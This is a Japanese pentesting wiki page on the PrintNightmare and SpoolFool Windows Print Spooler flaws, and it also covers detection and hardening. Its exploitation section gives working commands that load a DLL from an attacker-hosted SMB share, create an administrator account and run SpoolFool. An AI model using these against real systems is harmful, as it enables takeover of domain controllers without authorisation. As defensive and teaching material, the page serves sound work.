# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare（Windows Print SpoolerのRCE/LPE）

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmareは、Windowsの**Print Spooler**サービスに存在する一連の脆弱性の総称です。これらの脆弱性により、**SYSTEM権限で任意のコードを実行**でき、スプーラーがRPC経由で到達可能な場合は、**ドメインコントローラーやファイルサーバー上でリモートコード実行（RCE）** が可能になります。最も広く悪用されたCVEは、**CVE-2021-1675**（当初はLPEに分類）と**CVE-2021-34527**（完全なRCE）です。**CVE-2021-34481（「Point & Print」）** や**CVE-2022-21999（「SpoolFool」）** などの後続の問題から、攻撃対象領域が依然として完全には解消されていないことがわかります。

**ドライバーを利用したRCE/LPE**ではなく、スプーラー経由の**認証強制／リレー**について調べている場合は、[プリンター強制認証の悪用に関するこちらのページ](printers-spooler-service-abuse.md)をご覧ください。このページでは、**SYSTEMとしてのドライバー／DLLの読み込み**に焦点を当てています。

別個の**フォーム列挙ヒープオーバーフロー**と、管理者権限および`SeDebugPrivilege`を必要とするプロセス内到達可能性の制限については、[呼び出し元が宣言する出力長と、後方にパックされた文字列](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings)を参照してください。<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. 脆弱なコンポーネントとCVE

| 年 | CVE | 略称 | プリミティブ | 説明 |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|「PrintNightmare #1」|LPE|2021年6月の累積更新プログラムで修正されたが、CVE-2021-34527によって回避された|
|2021|CVE-2021-34527|「PrintNightmare」|RCE/LPE|`AddPrinterDriverEx`により、認証済みユーザーはリモート共有からドライバーDLLを読み込めます。2021年8月以降は通常、Point & Printポリシーを弱める必要があります|
|2021|CVE-2021-34481|「Point & Print」|LPE|管理者以外のユーザーによる未署名ドライバーのインストール|
|2022|CVE-2022-21999|「SpoolFool」|LPE|任意のディレクトリ作成 → DLL の配置 — 2021 年のパッチ適用後も動作|

いずれも、**MS-RPRN / MS-PAR RPC メソッド**（`RpcAddPrinterDriver`、`RpcAddPrinterDriverEx`、`RpcAsyncAddPrinterDriver`）のいずれかを悪用するか、**Point & Print** 内の信頼関係を利用します。

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. 悪用手法

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 リモートでのドメイン コントローラー侵害（CVE-2021-34527）

認証済みの**非特権**ドメイン ユーザーは、次の方法でリモートのスプーラー（多くの場合、ドメイン コントローラー）上で任意の DLL を **NT AUTHORITY\SYSTEM** として実行できます。

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

代表的な PoC には、**CVE-2021-1675.py**（Python/Impacket）、**SharpPrintNightmare.exe**（C#）、および **mimikatz** の Benjamin Delpy 作成モジュール `misc::printnightmare / lsa::addsid` があります。

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 ローカル権限昇格（サポート対象の Windows、2021～2024 年）

同じ API を**ローカルで**呼び出し、`C:\Windows\System32\spool\drivers\x64\3\` からドライバーを読み込むことで、SYSTEM 権限を取得できます。

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 パッチ適用済みホストでの最新のトリアージ

完全に更新されたホストでは、Windows がプリンター ドライバーのインストールをデフォルトで**管理者のみに制限**するようになったため（2021 年 8 月 10 日以降、`RestrictDriverInstallationToAdministrators=1`）、公開されている PrintNightmare の PoC は失敗することがよくあります。標的にエクスプロイトを試す前に、レガシー プリンターの導入に対応するために、その環境でこの安全対策がロールバックされていないか確認してください。<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

特に注目すべき弱い設定値は、通常次の 2 つです。<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Linux から PoC を実行する前に、標的が関連する印刷 RPC インターフェイスを公開しているか、手早く確認します。

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

新しい公開ツールの中には、DLL を送信する前に、より安全な**確認／一覧表示**のワークフローを利用できるものもあります。

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> 低権限ユーザーとして `RPC_E_ACCESS_DENIED`（`0x8001011b`）が返される場合、通常は通信障害ではなく、2021 年以降のデフォルト設定が適用されていることを示しています。

> Windows 11 22H2 以降およびそれ以降のクライアント ビルドでは、リモート印刷はデフォルトで**TCP 経由の RPC**を使用し、明示的に再有効化しない限り**名前付きパイプ経由の RPC**（`\PIPE\spoolss`）は無効です。古い PoC やラボの手順書では、名前付きパイプに接続できることを前提としている場合があります。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 「パッチ適用済み」ネットワークでの Package Point & Print の悪用

多くの企業環境では、ヘルプデスクやプリント サーバーの運用上、非管理者ユーザーによるドライバーのインストール／更新が引き続き必要だったため、2021 年の初期パッチ適用後も**ポリシー上、脆弱な状態**が続いていました。実際には、攻撃者の手順は次のようになります。

- セキュリティ プロンプトが完全に無効になっている場合は、**従来型の任意 DLL を使う PrintNightmare**が依然として最短の経路です。
- `Only use Package Point and Print` が有効な場合は、通常、生の DLL を直接配置するのではなく、**署名済みのパッケージ対応ドライバー**を使う経路に切り替える必要があります。<sup>[[3]](#references)</sup>
- 2024 年の調査では、**`Package Point and Print - Approved servers` だけでは強固な信頼境界にならない**ことが示されました。攻撃者が承認済みプリント サーバーの名前解決を偽装または乗っ取れる場合、ポリシー チェックを満たす悪意あるサーバーに、被害者をリダイレクトできます。<sup>[[4]](#references)</sup>
- UNC の強化と RPC-over-SMB の強制を組み合わせても、最新のクライアントが**TCP 経由の RPC にフォールバック**する可能性があるため、確実とは限りません。<sup>[[4]](#references)</sup>

このため、現在のPrintNightmare型攻撃は、2021年当初のPoCをそのまま再現するというより、**エンタープライズのプリンター展開ポリシーを悪用する**ケースが多くなっています。

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool（CVE-2022-21999）– 2021年の修正を回避

Microsoftの2021年のパッチはリモートからのドライバー読み込みを阻止しましたが、**ディレクトリのアクセス許可は強化しませんでした**。SpoolFoolは`SpoolDirectory`パラメーターを悪用して`C:\Windows\System32\spool\drivers\`配下に任意のディレクトリを作成し、ペイロードDLLを配置して、スプーラーに読み込ませます。<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> このエクスプロイトは、2022年2月の更新プログラム適用前であれば、Windows 7からWindows 11、およびServer 2012R2から2022までの、すべてのパッチが適用された環境で動作します。<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. 検出とハンティング

* **PrintServiceログ** – *Microsoft-Windows-PrintService/Operational*チャネルを有効にし、成功・失敗の両方の試行について、**イベントID 316**（ドライバーの追加／更新。通常はDLL名を含む）を監視します。疑わしいスプーラーモジュールやドライバーの読み込み失敗については、**イベントID 808/811**と組み合わせて確認します。
* **Sysmon** – 親プロセスが**spoolsv.exe**の場合、`C:\Windows\System32\spool\drivers\*`内での`Event ID 7`（イメージ読み込み）または`11/23`（ファイルの書き込み／削除）を監視します。
* **プロセスの系譜** – **spoolsv.exe**が`cmd.exe`、`rundll32.exe`、PowerShell、または予期しない未署名の子プロセスを起動した場合は、必ずアラートを発します。
* **ネットワークテレメトリ** – `spoolsv.exe`から攻撃者が管理する共有への予期しないSMBフェッチや、プリントサーバーとして動作すべきでないサーバーからの不審なプリンターRPC通信は、いずれも有力な検知の手掛かりです。

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. 緩和策と強化

1. **パッチを適用!** – Print SpoolerサービスがインストールされているすべてのWindowsホストに、最新の累積更新プログラムを適用します。
2. **不要な場所ではスプーラーを無効にする**。特にドメインコントローラーでは必ず無効にします。
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **ローカル印刷を許可したままリモート接続をブロックする** – グループポリシー：`Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`。
4. **ポイントアンドプリントを管理者のみに制限する**には、次の設定を行います。
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   詳しい手順については、Microsoft KB5005652を参照してください。<sup>[[1]](#references)</sup>
5. 業務上の要件により`RestrictDriverInstallationToAdministrators=0`にする必要がある場合は、その他のプリンターポリシーをすべて**部分的な緩和策にすぎない**ものとして扱ってください。最低限、**パッケージ対応ドライバー**を優先し、**パッケージポイントアンドプリントのみを使用する**を有効にして、**パッケージポイントアンドプリント - 承認済みサーバー**を明示的に指定したフォレスト内のプリントサーバーに限定してください。<sup>[[3]](#references)</sup>
6. プリンターのマッピング不具合を修正するためだけに、**プリンターRPCのプライバシー設定を元に戻さないでください**。`RpcAuthnLevelPrivacyEnabled=0`に設定した環境では、**CVE-2021-1678**対策として追加された強化が無効化されるため、通常、調査時には特に注意が必要です。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. 関連する調査／ツール

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)モジュール
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – `-check`、`-list`、`-delete`モードを備えた、標準的なImpacket実装
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – SMB経由の配信機能を内蔵し、複数ターゲットに対応、`MS-RPRN`と`MS-PAR`の両モードを備えたラッパー
* SharpPrintNightmare（C#）／Invoke-Nightmare（PowerShell）
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – パッケージポイントアンドプリントを通じて、持ち込みの脆弱なプリンタードライバーを悪用
* SpoolFoolのエクスプロイトと解説
* SpoolFoolおよびその他のスプーラーのバグに対する0patchのマイクロパッチ

ドライバーを読み込む代わりに、スプーラー経由で**認証を強制**したい場合は、[プリンター スプーラー サービスの悪用](printers-spooler-service-abuse.md)に進んでください。

---

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft – KB5005652：新しいポイント アンド プリントの既定のドライバー インストール動作を管理する](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool：CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – 2024年版 PrintNightmare 実践ガイド](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmareはまだ終わっていない](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - ER 11のリバース解析を活用する（研究全文PDF）](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
